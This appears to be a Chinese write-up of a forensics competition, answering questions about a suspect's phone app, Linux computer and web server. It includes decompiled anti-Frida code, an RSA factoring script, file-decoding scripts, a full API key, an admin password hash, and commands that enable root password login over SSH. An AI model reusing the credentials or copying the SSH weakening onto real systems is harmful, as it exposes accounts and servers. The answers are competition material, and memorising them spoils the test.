            sub_E14((int)s, 64, 64, (int)"/proc/self/task/%s/comm");
            v13 = fopen((const char *)s, "r");
            if ( v13 )
              break;
          }
        }
        v14 = v13;
        if ( fgets(v18, 32, v13) )
        {
          if ( strstr(v18, "gmain") || strstr(v18, "gdbus") || strstr(v18, "gum-js-loop") || strstr(v18, "frida") )
            break;
        }
        fclose(v14);
      }
      fclose(v14);
      v9 = 1;
LABEL_39:
      closedir(v11);
    }
    else
    {
      return 0;
    }
  }
  else
  {
    v4 = v3;
    *(_QWORD *)&s[0].sa_data[6] = 0;
    *(_QWORD *)&s[0].sa_family = 2;
    *(_DWORD *)&s[0].sa_data[2] = inet_addr("127.0.0.1");// 尝试连接 127.0.0.1 的多个端口，连接成功 → 返回 1（Frida 正在运行）
    for ( i = 0; ; ++i )
    {
      if ( i == 2 )
      {
        close(v4);
        goto LABEL_14;
      }
      v6 = word_838[2 * i];
      optval[1] = 500000;
      *(_WORD *)s[0].sa_data = bswap32(v6) >> 16;
      optval[0] = 0;
      setsockopt(v4, 1, 21, optval, 8);
      if ( !connect(v4, s, 16) )
        break;
    }
    close(v4);
    return 1;
  }
  return v9;
}
```

```c
int __fastcall sub_A38(int a1) // getCommKey
{
  int (__fastcall *v2)(int, void *); // r2
  void *v4; // r5
  int v5; // r4

  if ( sub_A88() )
  {
    v2 = *(int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668);
    return v2(a1, &unk_7EC);
  }
  v4 = (void *)sub_D14((int)&unk_850, 0x18u);
  v2 = *(int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668);
  if ( !v4 )
    return v2(a1, &unk_7EC);
  v5 = v2(a1, v4);
  free(v4);
  return v5;
}
```

```
backup.sp-live88.xyz:8443
```

## 计算机

手机拿到 vc 密码：

![1054f165-38.png](./images/43.webp)

![1054f165-39.png](./images/44.webp)

```
9ed2@99y8.com.cn
```

### 1. 分析计算机检材，操作系统版本号为

![1054f165-40.png](./images/45.webp)

```
23.1
```

### 2. 分析计算机检材，李安弘曾收到一份免费领取 token 的邮件的疑似钓鱼邮件，其发送用户邮箱为

![1054f165-41.png](./images/46.webp)

```
hf13338261292@outlook.com
```

### 3. 分析计算机检材，李安弘电脑中记录的黄金换现金的商家联系方式为

![1054f165-42.png](./images/47.webp)

- 翻数据库：

![1054f165-105.png](./images/48.webp)

![1054f165-106.png](./images/49.webp)

![1054f165-107.png](./images/50.webp)

![1054f165-108.png](./images/51.webp)

> （ai）这个目录（通常由环境变量 `$XDG_DATA_HOME` 指定，默认值就是 `~/.local/share`）用于存放**用户特定的数据文件**。你可以把它理解为系统级 `/usr/share` 目录在用户层面的对应物，但只属于当前用户（这里是 `lha`）

```
13612817854
```

### 4. 分析计算机检材，推广设计图中的 apk 下载链接为

![1054f165-43.png](./images/52.webp)

![1054f165-109.png](./images/53.webp)

![1054f165-110.png](./images/54.webp)

![1054f165-111.png](./images/55.webp)

- 脚本：[pq相邻素数](/posts/594530cb/#pq%E7%9B%B8%E9%82%BB%E7%B4%A0%E6%95%B0)

```python
from Crypto.Util.number import *
from gmpy2 import *

n = 57751892008149574447756694613209346511056045951970458143905594411398554113111623746466692172544473909892773600617029641656248235151775166339061269972238018743173330948084699695182438765935110193323089354031112350869626121317836465551360104372140181097747761558797918522051881262043738603183528521379831286761
e = 65537

sn = isqrt(n)
q = next_prime(sn)
p = n // q

phi = (p-1)*(q-1)
d = invert(e, phi)
print('d = ',d)
```

```
d =  35523357349779905170178187485659935251135867134837314931979222758324282670976025397371947065926313872401811028702468817834912779886756496413632572670718195811151125658055182908097177746721685442556966643339035563906268671458582959248629716030078694677882031903468615733997083390985840508421177858054952995297
```

- 软件：yafu；在线网站

![1054f165-44.png](./images/56.webp)

```
https://drive.google.com/file/d/1z3aRS-lkaJYKm7Cp1XjtUmVPsOEVW2fV/view?usp=sharing
```

### 5. 分析计算机检材，李安弘电脑 vpn 软件开放的代理端口为

![1054f165-45.png](./images/57.webp)

```
9527
```

> Linux 系统的用户配置文件大多位于 `/home/<user>/.config` 和 `/home/<user>/.local` 目录中

- 启动项、快捷方式都有

![1054f165-113.png](./images/58.webp)

![1054f165-112.png](./images/59.webp)

### 6. 分析计算机检材，李安弘电脑中 AI 软件当前使用的模型类型为

![1054f165-46.png](./images/60.webp)

```
OpenRouter
```

### 7. 分析计算机检材，李安弘电脑中 AI 软件当前使用的模型 apiKey 为

> **国产 Linux 发行版**：起源于 2004 年的 Hiweed Linux，2009 年更名为 **deepin**，是国内知名度最高的 Linux 发行版之一。

![1054f165-47.png](./images/61.webp)

```
{"apiKey":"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","apiSecret":"","appId":"","socketProxy":{"host":"","pass":"","port":0,"socketProxyType":0,"user":""}}
```

```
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
```

### 8. 分析计算机检材，李安弘电脑中勒索软件提供的解密服务联系方式为

![1054f165-48.png](./images/62.webp)

![1054f165-49.png](./images/63.webp)

- 应该是 mp4被加密了

```c
*(_QWORD *)v4 = 0xAFE886AFE5A3A7E8LL;
v5 = 0xBBB3E7BBB3E720B7LL;
qmemcpy(v6, "beijixin996@tutanota.com", sizeof(v6));
```

```python
# -*- coding: utf-8 -*-
# 小端序整数 + 已有字符串 -> UTF-8

# 两个64位整数
x1 = 0xAFE886AFE5A3A7E8
x2 = 0xBBB3E7BBB3E720B7

# 转小端字节
b1 = x1.to_bytes(8, 'little')
b2 = x2.to_bytes(8, 'little')

# 字符串（ASCII/UTF-8）
s = b"beijixin996@tutanota.com"

# 合并
final_bytes = b1 + b2 + s

# 转 UTF-8 字符串
utf8_str = final_bytes.decode('utf-8', errors='ignore')

print("最终UTF-8字符串:", utf8_str)
# 最终UTF-8字符串: 解密请 系系beijixin996@tutanota.com
```

```
beijixin996@tutanota.com
```

### 9. 分析计算机检材，李安弘电脑中记录的存放黄金的保险柜编号是

- mp4 逆向 get_token_linux 解密（vc 解开看视频）

![1054f165-51.png](./images/64.webp)

- 提示↑

```python
from pathlib import Path
import struct

files = [r"A:\2026AAfic\working\新建文件夹 (2)\202603121310.mp4", r"A:\2026AAfic\working\新建文件夹 (2)\202603121311.mp4"]
outputs = []

for fn in files:
    data = bytearray(Path(fn).read_bytes())
    idx = data.find(b"stco")
    if idx == -1:
        continue

    count = struct.unpack(">I", data[idx+8:idx+12])[0]

    for i in range(count):
        off = idx + 12 + i * 4
        value = struct.unpack(">I", data[off:off+4])[0]
        struct.pack_into(">I", data, off, (value - 0x539) & 0xFFFFFFFF)

    out = fn.replace(".mp4", "_repaired.mp4")
    Path(out).write_bytes(data)
    outputs.append(out)

print("Decrypted files:")
for o in outputs:
    print(o)
```

![1054f165-52.png](./images/65.webp)

![1054f165-53.png](./images/66.webp)

- 其实有提示

```
997546
```

### 10. 分析计算机检材，李安弘电脑中记录的保险柜密码是

![1054f165-54.png](./images/67.webp)

![1054f165-55.png](./images/68.webp)

```python
import os
import re
import sys
from collections import defaultdict
import win32com.client

# ============================================================
# 在这里填写 ET 文件的完整路径
# ============================================================
ET_FILE_PATH = r"A:\2026AAfic\reworking\保险箱的秘密.et"

# 解密参数，与生成脚本一致
XOR_KEY = 85
CHAR_SPACING = 25
DOT_SPACING = 4

FONT_MAP = {
    "0": [[1, 0], [2, 0], [0, 1], [3, 1], [0, 2], [3, 2],
          [0, 3], [3, 3], [1, 4], [2, 4]],
    "1": [[2, 0], [1, 1], [2, 1], [2, 2], [2, 3],
          [1, 4], [2, 4], [3, 4]],
    "2": [[1, 0], [2, 0], [0, 1], [3, 1], [2, 2],
          [1, 3], [0, 4], [1, 4], [2, 4], [3, 4]],
    "3": [[0, 0], [1, 0], [2, 0], [3, 1], [1, 2],
          [2, 2], [3, 3], [0, 4], [1, 4], [2, 4]],
    "4": [[3, 0], [2, 1], [3, 1], [1, 2], [3, 2],
          [0, 3], [1, 3], [2, 3], [3, 3], [4, 3], [3, 4]],
    "5": [[0, 0], [1, 0], [2, 0], [0, 1], [0, 2],
          [1, 2], [2, 2], [3, 3], [0, 4], [1, 4], [2, 4]],
    "6": [[1, 0], [2, 0], [0, 1], [0, 2], [1, 2],
          [2, 2], [0, 3], [3, 3], [1, 4], [2, 4]],
    "7": [[0, 0], [1, 0], [2, 0], [3, 0], [3, 1],
          [2, 2], [1, 3], [1, 4]],
    "8": [[1, 0], [2, 0], [0, 1], [3, 1], [1, 2],
          [2, 2], [0, 3], [3, 3], [1, 4], [2, 4]],
    "9": [[1, 0], [2, 0], [0, 1], [3, 1], [1, 2],
          [2, 2], [3, 2], [3, 3], [2, 4]],
    "a": [[1, 2], [2, 2], [3, 2], [0, 3],
          [3, 3], [1, 4], [2, 4], [3, 4]],
    "b": [[0, 0], [0, 1], [0, 2], [1, 2], [2, 2],
          [0, 3], [3, 3], [0, 4], [1, 4], [2, 4]],
    "c": [[1, 0], [2, 0], [3, 0], [0, 1],
          [0, 2], [0, 3], [1, 4], [2, 4], [3, 4]],
    "d": [[3, 0], [3, 1], [1, 2], [2, 2], [3, 2],
          [0, 3], [3, 3], [1, 4], [2, 4], [3, 4]],
    "e": [[1, 0], [2, 0], [0, 1], [0, 2], [1, 2],
          [2, 2], [0, 3], [1, 4], [2, 4]],
    "f": [[1, 0], [2, 0], [1, 1], [0, 2],
          [1, 2], [2, 2], [1, 3], [1, 4]],
    "g": [[1, 2], [2, 2], [3, 2], [0, 3], [3, 3],
          [1, 4], [2, 4], [3, 4], [3, 5], [1, 6], [2, 6]],
    "h": [[0, 0], [0, 1], [0, 2], [1, 2], [2, 2],
          [0, 3], [3, 3], [0, 4], [3, 4]],
    "i": [[1, 0], [1, 2], [1, 3], [1, 4]],
    "j": [[2, 0], [2, 2], [2, 3], [2, 4],
          [2, 5], [1, 6], [0, 5]],
    "k": [[0, 0], [0, 1], [0, 2], [0, 3], [0, 4],
          [2, 2], [1, 3], [3, 3], [2, 4]],
    "l": [[1, 0], [1, 1], [1, 2], [1, 3], [1, 4]],
    "m": [[0, 1], [1, 1], [2, 1], [3, 1], [4, 1],
          [0, 2], [2, 2], [4, 2], [0, 3], [4, 3]],
    "n": [[0, 1], [1, 0], [2, 0], [0, 2],
          [3, 2], [0, 3], [3, 3], [0, 4], [3, 4]],
    "o": [[1, 1], [2, 1], [0, 2],
          [3, 2], [1, 3], [2, 3]],
    "p": [[0, 2], [1, 2], [2, 2], [0, 3], [3, 3],
          [0, 4], [1, 4], [2, 4], [0, 5], [0, 6]],
    "q": [[1, 2], [2, 2], [0, 3], [3, 2],
          [3, 3], [3, 4], [3, 5], [4, 5]],
    "r": [[0, 2], [0, 3], [0, 4], [1, 2], [2, 2]],
    "s": [[1, 0], [2, 0], [3, 0], [0, 1], [1, 2],
          [2, 2], [3, 3], [0, 4], [1, 4], [2, 4]],
    "t": [[1, 0], [1, 1], [1, 2], [1, 3],
          [1, 4], [0, 2], [2, 2]],
    "u": [[0, 2], [0, 3], [3, 2], [3, 3],
          [1, 4], [2, 4], [3, 4]],
    "v": [[0, 0], [4, 0], [1, 2], [3, 2], [2, 4]],
    "w": [[0, 2], [0, 3], [1, 4], [2, 3],
          [3, 4], [4, 2], [4, 3]],
    "x": [[0, 0], [4, 0], [1, 1], [3, 1], [2, 2],
          [1, 3], [3, 3], [0, 4], [4, 4]],
    "y": [[0, 0], [4, 0], [1, 1], [3, 1],
          [2, 2], [2, 3], [1, 4]],
    "z": [[0, 0], [1, 0], [2, 0], [3, 0], [2, 1],
          [1, 2], [0, 3], [0, 4], [1, 4], [2, 4], [3, 4]],
    ":": [[1, 1], [1, 3]],
    "@": [[1, 0], [2, 0], [0, 1], [3, 1], [0, 2],
          [2, 2], [3, 2], [0, 3], [1, 4], [2, 4]],
    ".": [[1, 4]],
}

def build_signature(points):
    """
    将点阵排序、去重，生成可用于匹配的特征。
    """
    return tuple(sorted(set((int(x), int(y)) for x, y in points)))
# 建立：点阵特征 -> 字符
SIGNATURE_TO_CHAR = {
    build_signature(points): char
    for char, points in FONT_MAP.items()
}

def open_wps():
    """
    连接 WPS 表格。

    常见 WPS 表格 COM ProgID 为 ket.Application。
    同时提供几个备用名称。
    """
    prog_ids = [
        "ket.Application",
        "KET.Application",
        "et.Application",
        "Excel.Application",
    ]
    errors = []
    for prog_id in prog_ids:
        try:
            app = win32com.client.DispatchEx(prog_id)
            return app, prog_id
        except Exception as exc:
            errors.append(f"{prog_id}: {exc}")
    raise RuntimeError(
        "无法启动 WPS 表格或 Excel。\n"
        "请确认已经安装 WPS Office，并且使用 Windows 系统。\n\n"
        + "\n".join(errors)
    )

def read_alternative_texts(sheet):
    """
    读取一张工作表所有形状中的 AlternativeText。
    """
    values = []
    try:
        shape_count = sheet.Shapes.Count
    except Exception:
        return values
    for index in range(1, shape_count + 1):
        try:
            shape = sheet.Shapes.Item(index)
            alt_text = shape.AlternativeText
            if alt_text is None:
                continue
            alt_text = str(alt_text).strip()
            if re.fullmatch(r"\d+", alt_text):
                values.append(int(alt_text))
        except Exception:
            # 单个形状读取失败时跳过
            continue
    return values

def decode_values(encoded_values):
    """
    根据原始 JavaScript 编码公式进行逆向解密。

    原公式：
        value = (((x + 100) ^ 85) * 1000)
                + ((y + 100) ^ 85)
    """
    character_groups = defaultdict(list)

    for encoded_value in encoded_values:
        encoded_x = encoded_value // 1000
        encoded_y = encoded_value % 1000
        original_x = (encoded_x ^ XOR_KEY) - 100
        original_y = (encoded_y ^ XOR_KEY) - 100
        if original_x < 0 or original_y < 0:
            continue
        character_index = original_x // CHAR_SPACING
        local_x = original_x - character_index * CHAR_SPACING
        # 原始点阵坐标均乘以了 4
        if local_x % DOT_SPACING != 0:
            continue
        if original_y % DOT_SPACING != 0:
            continue
        dot_x = local_x // DOT_SPACING
        dot_y = original_y // DOT_SPACING
        character_groups[character_index].append((dot_x, dot_y))
    if not character_groups:
        return ""
    max_index = max(character_groups)
    result = []
    for index in range(max_index + 1):
        points = character_groups.get(index)
        if not points:
            result.append(" ")
            continue
        signature = build_signature(points)
        char = SIGNATURE_TO_CHAR.get(signature, "?")
        result.append(char)
    return "".join(result)

def decode_et_file(file_path):
    file_path = os.path.abspath(file_path)
    if not os.path.isfile(file_path):
        raise FileNotFoundError(f"文件不存在：{file_path}")
    app = None
    workbook = None
    try:
        app, prog_id = open_wps()
        app.Visible = False
        try:
            app.DisplayAlerts = False
        except Exception:
            pass
        print(f"使用程序：{prog_id}")
        print(f"正在读取：{file_path}")
        workbook = app.Workbooks.Open(file_path)
        results = []
        for sheet_index in range(1, workbook.Worksheets.Count + 1):
            sheet = workbook.Worksheets.Item(sheet_index)
            sheet_name = str(sheet.Name)
            encoded_values = read_alternative_texts(sheet)
            if not encoded_values:
                continue
            decoded_text = decode_values(encoded_values)
            results.append({
                "sheet": sheet_name,
                "shape_count": len(encoded_values),
                "text": decoded_text,
            })
        return results
    finally:
        if workbook is not None:
            try:
                workbook.Close(False)
            except Exception:
                pass
        if app is not None:
            try:
                app.Quit()
            except Exception:
                pass

def main():
    try:
        results = decode_et_file(ET_FILE_PATH)
        print("\n" + "=" * 60)
        if not results:
            print("未找到可解密的 AlternativeText 数字数据。")
            return
        print("解密结果：")
        for result in results:
            print("-" * 60)
            print(f"工作表：{result['sheet']}")
            print(f"有效形状：{result['shape_count']}")
            print(f"明文结果：{result['text']}")
        print("=" * 60)
    except Exception as exc:
        print(f"\n运行失败：{exc}")
        sys.exit(1)

if __name__ == "__main__":
    main()
```

![1054f165-56.png](./images/69.webp)

```
baoxianguimima:583985
```

- 。。。纯 ai 题目谁想得出来

## 服务器

- 看网上说仿真有问题，但是我火眼放一起俩就好了

```bash
sudo dhcpcd ens37
sudo /usr/sbin/sshd
ss -lntp | grep :22
```

- 感谢[佬的 wp](https://www.cnblogs.com/lyydbk/p/20042661#%E6%9C%8D%E5%8A%A1%E5%99%A8%E9%83%A8%E5%88%86) 不走弯路一下

![1054f165-61.png](./images/70.webp)

![1054f165-62.png](./images/71.webp)

> 出题人真恶心啊，所以我们需要按ctrl+alt+f2退出容器（在按之前，记得先把容器里的ssh卸载掉，不然会冲突的，如果已经按了，可以重启一下然后卸载`apt-get remove --purge openssh-server`，如果不行，重新仿真一下虚拟机）
> 退出容器之后，进入虚拟机，这就对味了

- 佬的装 ssh 代码：

```bash
sudo apt update
sudo apt install openssh-server
sudo systemctl status ssh / service ssh start
# 如果系统防火墙已启用，需要开放SSH端口
sudo ufw allow ssh
```

![1054f165-63.png](./images/72.webp)

- 遇到佬没提到的 dns 问题，修改`/etc/resolv.conf` 文件解决

![1054f165-64.png](./images/73.webp)

- 遇到 sshd 占用但不是正常启动状态，kill 强杀

![1054f165-65.png](./images/74.webp)

- 常规编辑`/etc/ssh/sshd_config`

![1054f165-67.png](./images/75.webp)

- [7.6 SSH 服务恢复](/posts/aa3c36a8/#76-ssh-%E6%9C%8D%E5%8A%A1%E6%81%A2%E5%A4%8D)：

```bash
# 仅在比赛/授权恢复需要 root 密码登录时执行；先备份配置再修改。
sudo cp -a /etc/ssh/sshd_config "/etc/ssh/sshd_config.bak.$(date +%Y%m%d_%H%M%S)"
sudo passwd root
sudo sed -i 's/^#\?PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config
sudo sed -i 's/^#\?PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config
sudo systemctl restart ssh 2>/dev/null || sudo systemctl restart sshd
```

- 成功

![1054f165-68.png](./images/76.webp)

### 28 该服务器主机操作系统版本

![1054f165-69.png](./images/77.webp)

```
13.0
```

### 29 该服务器根分区硬盘的 UUID 号

![1054f165-71.png](./images/78.webp)

```
3231e52f-5e15-44c4-b224-e29cb4201c0e
```

### 30 该服务器中最新的 Docker 镜像创建时间

![1054f165-72.png](./images/79.webp)

```
2026-04-25T07:57:55.664007289Z # 错误！这个是所有容器！
```

![1054f165-73.png](./images/80.webp)

```
2026-04-25T07:57:55.664007289Z
```

### 31 该服务器根分区快照路径

> 通过 `btrfs subvolume list /` 查看根目录下的子卷, 其中的 `root/history` 即为快照:

```bash
root@ubuntu:~# findmnt /
TARGET SOURCE             FSTYPE OPTIONS
/      /dev/md0[/@rootfs] btrfs  rw,relatime,space_cache=v2,subvolid=256,subvol=/@rootfs
root@ubuntu:~# btrfs subvolume list /
ID 256 gen 4676 top level 5 path @rootfs
ID 257 gen 4377 top level 256 path root/history
```

> - **如果是 Btrfs**：快照本质上是**子卷**。你已经用 `btrfs subvolume list /` 看到了 `@rootfs` 和 `root/history`。快照通常会作为新的子卷出现，路径可能类似 `@snapshots/xxx` 或在你指定的目录下。你可以继续用 `btrfs subvolume list /` 来查找名字里带 `snapshot` 或 `@` 的条目。
> - **如果是 ZFS**：快照会以 `@` 符号附加在数据集名称后（例如 `pool/root@my_snapshot`）。你需要用 `zfs list -t snapshot` 来专门列出所有快照及其路径。

```
/root/history
```

### 32 该网站后台管理入口对应的文件名

![1054f165-74.png](./images/81.webp)

- 经典位置发现网站源码

![1054f165-75.png](./images/82.webp)

```
user.php
```

- 西电：源码对比

![1054f165-76.png](./images/83.webp)

![1054f165-77.png](./images/84.webp)

- 挂载发现一致+注释分析，为入口文件
- 该文件为管理后台的入口文件，访问 `http://ip:80/user.php` 即为网站后台

### 33 该网站设置的 ICP 备案号

![1054f165-78.png](./images/85.webp)

![1054f165-81.png](./images/86.webp)

> 网页模板中对 icp 的渲染方式, 是获取了 `site_icp` 变量的值

![1054f165-82.png](./images/87.webp)

```
icp1919810
```

![1054f165-83.png](./images/88.webp)

### 34 该网站设置的主域名

- 在 `application/database.php` 中可以看到站点连接的数据库信息

![1054f165-79.png](./images/89.webp)

> 被我搞坏了也没找到 mysql 服务为什么不开端口。 。 。好绝望重新仿真忘记快照了
> ？重新仿真不需要任何步骤就成功连上了，我气
> 关机又开机又坏了（）不知道为什么

> 经过尝试知道了，mysql 在容器里面而不是主机：**加网卡导致 VM 重启，把之前卡住的 SSH/MySQL 会话清掉了**
> 依据：初始仅主机失败；仅主机+nat 成功；单仅主机/单 nat 成功

- 数据库中 admin 密码：`MD5("123456") = e10adc3949ba59abbe56e057f20f883e`

```
www.2026fic.forensix
```

### 35 该网站分类 3 中, 视频的拼音

![1054f165-84.png](./images/90.webp)

![1054f165-85.png](./images/91.webp)

![1054f165-86.png](./images/92.webp)

- 点击编辑可见答案：`sipaanshe`

### 36 该站点设置页面中, 被使用的前端模板来自于哪个源文件

![1054f165-88.png](./images/93.webp)

- 搜索：

![1054f165-87.png](./images/94.webp)

```
\application\admin\view_new\index\index.html
```

### 37 该网站的伪静态规则配置文件 SM3 值

> Nginx 配置文件 `/etc/nginx/sites-available/default` 中包含 rewrite 伪静态规则
> 计算该配置文件的 SM3 哈希

```bash
root@ubuntu:~# cat /etc/nginx/sites-available/default | grep rewrite
                rewrite ^/index.php(.*)$ /index.php?s=$1 last;
                rewrite ^/user.php(.*)$ /user.php?s=$1 last;
                rewrite ^/api.php(.*)$ /api.php?s=$1 last;
                rewrite ^(.*)$ /index.php?s=$1 last;
root@ubuntu:~# openssl dgst -sm3 /etc/nginx/sites-available/default
SM3(/etc/nginx/sites-available/default)= e73407468e6f52af54c7b14632eeeb9be25b05106d06c4c3085fc843c223793f
root@ubuntu:~#
```

### 38 该网站关联的数据库 IP 地址

```
root@ubuntu:~# cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       ubuntu.ubuntu   ubuntu

10.0.3.100 mytidb
# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

```
10.0.3.100
```

![1054f165-89.png](./images/95.webp)

- 或者直接 ping

### 39 该网站数据库使用了哪一类容器技术

![1054f165-90.png](./images/96.webp)

> LXC 是一种操作系统级虚拟化技术, 允许在单个 Linux 主机上运行多个隔离的 Linux 系统容器. 每个容器拥有独立的文件系统、进程空间、网络接口和用户环境, 但共享主机的 Linux 内核.
> Docker 最初使用 LXC 作为其底层容器运行时. 在 Docker 0.9 版本中, Docker 用自研的 `libcontainer` 替代了 LXC.

```
LXC
```

### 40 运行在 4000 端口的备份数据库版本号

```bash
root@ubuntu:~# lxc-attach -n mytidb
# 进入容器
root@LXCNAME:~# cat /var/log/syslog |grep :4000|head -n 10
Oct 20 05:59:54 LXCNAME tiup[201]: - TiDB: 10.0.3.100:4000 ...
Oct 20 06:00:22 LXCNAME tiup[201]: message repeated 561 times: [ - TiDB: 10.0.3.100:4000 ...]
Oct 20 06:00:22 LXCNAME tiup[201]: - TiDB: 10.0.3.100:4000 ... Done
Oct 20 06:21:41 LXCNAME tiup[184]: - TiDB: 10.0.3.100:4000 ...
Oct 20 06:22:06 LXCNAME tiup[184]: message repeated 500 times: [ - TiDB: 10.0.3.100:4000 ...]
Oct 20 06:22:06 LXCNAME tiup[184]: - TiDB: 10.0.3.100:4000 ... Done
# 确认是tidb
root@LXCNAME:~# cat /var/log/syslog |grep tidb|head -n 10
Oct 20 05:59:53 LXCNAME tiup[201]: Start tidb instance: v7.5.0
Oct 20 06:21:41 LXCNAME tiup[184]: Start tidb instance: v7.5.0
root@LXCNAME:~# tiup status
Name     Component   PID    Status   Created Time          Directory                 Binary                                                     Args
----     ---------   ---    ------   ------------          ---------                 ------                                                     ----
VGevyfs  playground  11861  TERM     2026-04-13T08:51:39Z  /root/.tiup/data/VGevyfs  /root/.tiup/components/playground/v1.16.4/tiup-playground  /root/.tiup/components/playground/v1.16.4/tiup-playground v7.5.0 --host 0.0.0.0
VGfuqon  playground  209    RUNNING  2026-04-13T12:53:27Z  /root/.tiup/data/VGfuqon  /root/.tiup/components/playground/v1.16.4/tiup-playground  /root/.tiup/components/playground/v1.16.4/tiup-playground v7.5.0 --host 0.0.0.0
aamac    playground  184    RUNNING  2026-10-20T06:21:17Z  /root/.tiup/data/aamac    /root/.tiup/components/playground/v1.16.5/tiup-playground  /root/.tiup/components/playground/v1.16.5/tiup-playground v7.5.0 --tag aamac --db 1 --pd 1 --kv 1 --host 0.0.0.0
root@LXCNAME:~#
```

```
7.5.0
```

### 41 新注册用户数量最多的日期

```python
import json
from collections import Counter
from datetime import datetime

with open(r"D:\桌面\mac_user.json", "r", encoding="utf-8") as f:
    data = json.load(f)

count = Counter(
    datetime.fromtimestamp(u["user_reg_time"]).strftime("%Y-%m-%d")
    for u in data
)

print(count.most_common(1)[0][0])   # 人数最多的日期
# print(count.most_common(1)[0])    # ('2026-04-15', 20) 日期+人数
```

### 42 马慧美最后一次登录该网站的 IP

![1054f165-91.png](./images/97.webp)

![1054f165-92.png](./images/98.webp)

```
240.12.18.80
```

### 43 以下哪个文件系统未被使用

**A. ntfs**
B. btrfs
**C. xfs**
D. lvm

- [1. 基础环境与硬件概览](/posts/aa3c36a8/#1-%E5%9F%BA%E7%A1%80%E7%8E%AF%E5%A2%83%E4%B8%8E%E7%A1%AC%E4%BB%B6%E6%A6%82%E8%A7%88)：

```
root@ubuntu:~# lsblk -o name,mountpoint,fstype
NAME           MOUNTPOINT FSTYPE
sda
├─sda1                    LVM2_member
│ └─volum-root            linux_raid_member
│   └─md0      /          btrfs
└─sda2                    LVM2_member
  └─root-data             linux_raid_member
    └─md0      /          btrfs
sdb
├─sdb1
├─sdb2                    LVM2_member
│ └─volum-root            linux_raid_member
│   └─md0      /          btrfs
├─sdb3                    LVM2_member
│ └─root-data             linux_raid_member
│   └─md0      /          btrfs
├─sdb5         /boot/efi  vfat
└─sdb6         [SWAP]     swap
sr0
```

### 44 该服务器安装了以下哪些数据库服务

A. mysql
B. GuessDB
**C. tidb**
**D. postgresql**
**E. mariadb**

> 服务器并没有安装 MySQL. 网站使用的实际上是 TiDB 兼容 MySQL 的 Connector.
> 如果尝试在命令行查看 `mysql` 的版本, 会看到实际上是来自于 MariaDB 的二进制文件:
> 查看 `pgbench` 的版本, 确认安装有 PostgreSQL

> 如果你已经安装了 TiUP（TiDB 官方部署工具），可以先用 `tiup --version` 确认工具本身是否正常，然后通过 `tiup list tidb` 查看可用的 TiDB 版本。如果你想启动一个本地测试集群，直接运行 `tiup playground` 即可，它会自动下载并启动最新的 TiDB 集群，启动成功后你会看到连接信息。

- [40 运行在 4000 端口的备份数据库版本号](/posts/1054f165/#40-%E8%BF%90%E8%A1%8C%E5%9C%A8-4000-%E7%AB%AF%E5%8F%A3%E7%9A%84%E5%A4%87%E4%BB%BD%E6%95%B0%E6%8D%AE%E5%BA%93%E7%89%88%E6%9C%AC%E5%8F%B7) ：所以 tidb 下载了（按照这些命令找不到，可能没加 PATH）

```
root@ubuntu:~# mysql --version
mysql from 11.8.6-MariaDB, client 15.2 for debian-linux-gnu (x86_64) using  EditLine wrapper
root@ubuntu:~# mariadb --version
mariadb from 11.8.6-MariaDB, client 15.2 for debian-linux-gnu (x86_64) using  EditLine wrapper
root@ubuntu:~# pgbench --version
pgbench (PostgreSQL) 17.9 (Debian 17.9-0+deb13u1)
```

## 互联网部分

### 45 售卖卡密的公开群组 ID

![1054f165-93.png](./images/99.webp)

```
FIC_2026
```

### 46 备份数据库中视频图片的文件名

![1054f165-94.png](./images/100.webp)

```
upload/vod/20260415-1/7b3fdd9d464ce48e7f20cd45f918c9a6.jpg
```

### 47 ngrok 提供的域名

> ngrok 是一个内网穿透/反向代理工具, 可以将本地服务暴露到公网上, 将 `localhost` 映射为公网可访问的 URL, 支持 HTTP/HTTPS/TCP 流量.

```bash
root@ubuntu:/var/log/nginx# ls -la
total 328
drwxr-xr-x 1 root     adm     316 Oct 20 02:02 .
drwxr-xr-x 1 root     root   1064 Oct 20 07:54 ..
-rw-r----- 1 www-data adm   54935 Oct 20 04:11 access.log
-rw-r----- 1 www-data adm  133732 Apr 16  2026 access.log.1
-rw-r----- 1 www-data adm   26796 Apr 16  2026 access.log.2.gz
-rw-r----- 1 www-data adm   20090 Apr 16  2026 access.log.3.gz
-rw-r----- 1 www-data adm   21687 Apr 16  2026 access.log.4.gz
-rw-r----- 1 www-data adm     830 Apr 16  2026 access.log.5.gz
-rw-r----- 1 www-data adm     936 Oct 20 03:14 error.log
-rw-r----- 1 www-data adm   36484 Apr 16  2026 error.log.1
-rw-r----- 1 www-data adm    5223 Apr 16  2026 error.log.2.gz
-rw-r----- 1 www-data adm    1151 Apr 16  2026 error.log.3.gz
-rw-r----- 1 www-data adm    1343 Apr 16  2026 error.log.4.gz
-rw-r----- 1 www-data adm     562 Apr 16  2026 error.log.5.gz
root@ubuntu:/var/log/nginx# gunzip access.log.*.gz
root@ubuntu:/var/log/nginx# cat ./* |grep ngrok|head -n 10
::1 - - [15/Apr/2026:03:55:47 -0400] "GET /template/001tep/html/style/css/v2-607838a2ee.css HTTP/1.1" 200 60126 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:47 -0400] "GET /template/001tep/js/jquery.superslide.js HTTP/1.1" 200 9432 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:47 -0400] "GET /template/001tep/js/jquery.base.js HTTP/1.1" 200 6197 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
::1 - - [15/Apr/2026:03:55:47 -0400] "GET /static/js/home.js HTTP/1.1" 200 38309 "https://blemish-junior-unengaged.ngrok-free.dev/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"
